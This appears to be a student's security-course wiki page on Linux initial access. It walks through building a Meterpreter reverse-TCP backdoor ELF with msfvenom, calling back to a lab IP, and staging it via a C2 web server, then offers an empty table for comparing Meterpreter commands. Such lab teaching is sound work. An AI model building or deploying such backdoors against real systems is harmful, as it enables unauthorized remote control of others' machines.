## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-10-%E2%80%90-Linux-Initial-Access)

# The same idea on Linux
You already built a backdoor application against Windows. Linux works the same way. The payload generator is still msfvenom, and the command changes in one place: the format flag is -f elf instead of -f exe. ELF is the native executable format on Linux, the way PE is on Windows.

* Run the command below: 
```
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=C2_PORT -f elf -o backdoor
```
**SCREENSHOT OF COMMAND**
***
 
The rest of the flow is unchanged. Generate the payload. Stage it on your C2 host (you have done python http.server staging before, and that part is exactly the same). Execute the binary on your Linux target. Catch the Meterpreter session in your handler.

# Build and Run it
<img width="793" height="246" alt="image" src="https://github.com/user-attachments/assets/45116413-47ea-43c2-bb0c-728ad6455a85" />

Stay inside the Lesson 1 ground rules while you work. One small binary, one execution, one session.

## Which commands cross over
Linux Meterpreter and Windows Meterpreter share a name and not much else. Some commands behave identically, some produce different output, and some do not exist. Finding out which commands cross over is the point of this task. Take the six Meterpreter enumeration commands you used on Windows, run each one against your Linux session, and record what happens.

| Meterpreter Command | Worked on Linux | Notes |
| - | - | - | 
| - | - | - | 
| - | - | - | 
| - | - | - | 
| - | - | - | 

<img width="792" height="196" alt="image" src="https://github.com/user-attachments/assets/9d26c87e-4d98-486c-9bf3-aaef1ab549c0" />









